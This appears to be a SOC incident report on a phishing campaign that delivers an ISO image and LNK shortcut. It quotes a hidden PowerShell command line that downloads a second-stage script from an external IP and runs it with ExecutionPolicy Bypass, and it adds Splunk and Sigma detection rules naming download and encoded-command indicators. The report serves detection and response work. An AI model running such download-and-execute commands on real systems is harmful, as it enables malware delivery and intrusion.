# Scenario 13: Phishing Delivery via ISO Containers & LNK Shortcuts (Initial Access & Execution)

## 📌 Executive Summary
This report investigates a targeted phishing campaign that bypassed traditional email filters using an ISO disk image (Q4_Statement.iso) as a container. Upon mounting the ISO, the user executed a malicious LNK shortcut. The execution chain leveraged explorer.exe to spawn a hidden cmd.exe process, which in turn invoked powershell.exe to download a second-stage payload (stage2.ps1) from an external IP (203.0.113.77) and execute it using -ExecutionPolicy Bypass.

## 🔍 Phase 1: Process & Network Telemetry Analysis
Correlation of Sysmon and endpoint telemetry captured during the incident window revealed the following malicious behavior.

### Extracted Incident Telemetry:
| Timestamp (UTC) | Host | Parent Process | Child Process | Command Line / Indicator | Triage & Analysis Notes |
| :--- | :--- | :--- | :--- | :--- | :--- |
| 2026-12-01 07:45:10 | WKSTN-ACC-07 | explorer.exe | cmd.exe | cmd.exe /c start /min powershell.exe -w hidden -nop -c "Invoke-WebRequest -Uri 'http://203.0.113.77/stage2.ps1' -OutFile C:\Users\Public\stage2.ps1; powershell.exe -ExecutionPolicy Bypass -File C:\Users\Public\stage2.ps1" | True Positive: User mounted ISO and clicked LNK, triggering a hidden download and execution chain. |

Key Observation: Legitimate users clicking a file shortcut should not result in explorer.exe spawning a hidden cmd.exe that downloads remote scripts. The use of -w hidden, -nop, and -ExecutionPolicy Bypass are strong indicators of malicious intent.

## 🧪 Phase 2: Exploitation Mechanics & Code Intuition
* ISO & LNK Evasion: Attackers use ISO files to bypass email gateway filters that typically block .exe or .ps1 attachments. Once mounted, the OS treats the contents as a local CD-ROM, and LNK shortcuts are executed directly by explorer.exe.
* Process Lineage: The transition from explorer.exe -> cmd.exe -> powershell.exe is a classic execution chain for fileless or remote payload delivery. The start /min and -w hidden flags are used to hide the terminal window from the victim.
* Staging & Execution: Invoke-WebRequest downloads the payload to a public directory (C:\Users\Public) to avoid permission issues, and then executes it directly from disk using -File and -ExecutionPolicy Bypass.

## 🛡️ Phase 3: Incident Response & Mitigation (NIST Framework)

### 1. Active Containment
* Immediately isolated WKSTN-ACC-07 from the network to prevent lateral movement or further C2 communication.
* Terminated the powershell.exe process and quarantined the downloaded stage2.ps1 file.
* Blocked the malicious IP 203.0.113.77 at the perimeter firewall and proxy level.

### 2. Hardening Measures
* Disabled the automatic mounting of ISO files via Group Policy (GPO) for non-administrative users.
* Configured PowerShell Constrained Language Mode to restrict Invoke-WebRequest and -ExecutionPolicy Bypass.
* Implemented email filtering rules to flag or block ISO, IMG, and VHD attachments.

## 🎯 Phase 4: Behavioral Detection Engineering

### 1. Splunk SPL Query
```splunk
index=sysmon EventCode=1
| search ParentImage IN ("*\\explorer.exe", "*\\winword.exe", "*\\excel.exe")
  AND Image IN ("*\\cmd.exe", "*\\powershell.exe")
| eval risk_level=if(match(CommandLine, "(?i)(-w hidden|Invoke-WebRequest|DownloadString|FromBase64String|-enc)"), "Critical", "High")
| table _time, host, ParentImage, Image, CommandLine, risk_level
```
2. Sigma Rule (YAML) - The Engineering Trade-off

Note: This rule was audited using Sigma-Intuition. The initial draft scored 35/100 (flagged for wildcards and missing -enc coverage). After refining the paths to exact locations and adding encoded-command indicators, it achieved a perfect 100/100. We deliberately accepted the narrower path scope (Exact Paths instead of wildcards) to prioritize precision and eliminate false positives.
```Sigma Rule
title: Explorer or Office Spawning Shell with Suspicious Indicators
id: c3d4e5f6-a7b8-9c0d-1e2f-3a4b5c6d7e13
status: experimental
description: Detects explorer.exe or Office applications spawning command or PowerShell processes with hidden, download, or encoded execution indicators.
author: Ahmad Alqassab
date: 2026/12/1
references:
  - https://github.com/AHMAD9ALKASAB/SOC-Incident-Reports
logsource:
  product: windows
  service: sysmon
detection:
  selection_parent:
    - ParentImage: 'C:\Windows\explorer.exe'
    - ParentImage|startswith: 'C:\Program Files\Microsoft Office'
  selection_shell:
    - Image: 'C:\Windows\System32\cmd.exe'
    - Image: 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'
  selection_cmdline:
    CommandLine|contains:
      - '-w hidden'
      - 'Invoke-WebRequest'
      - 'DownloadString'
      - 'FromBase64String'
      - '-enc'
      - '-EncodedCommand'
  condition: selection_parent and selection_shell and selection_cmdline
falsepositives:
  - Legitimate administrative or automated tasks matching these patterns.
level: high
tags:
  - attack.initial_access
  - attack.execution
```
💡 Philosophy: "Code Intuition" (فراسة الكود)

Adversaries exploit human trust and OS features (like ISO mounting) to bypass perimeter defenses. Effective detection engineering doesn't just rely on file hashes; it focuses on Behavioral Process Lineage. We must ask: Why is the file explorer downloading a remote script? Documenting the trade-offs (like exact paths vs. wildcard coverage) is what separates a script kiddie from a true detection engineer.
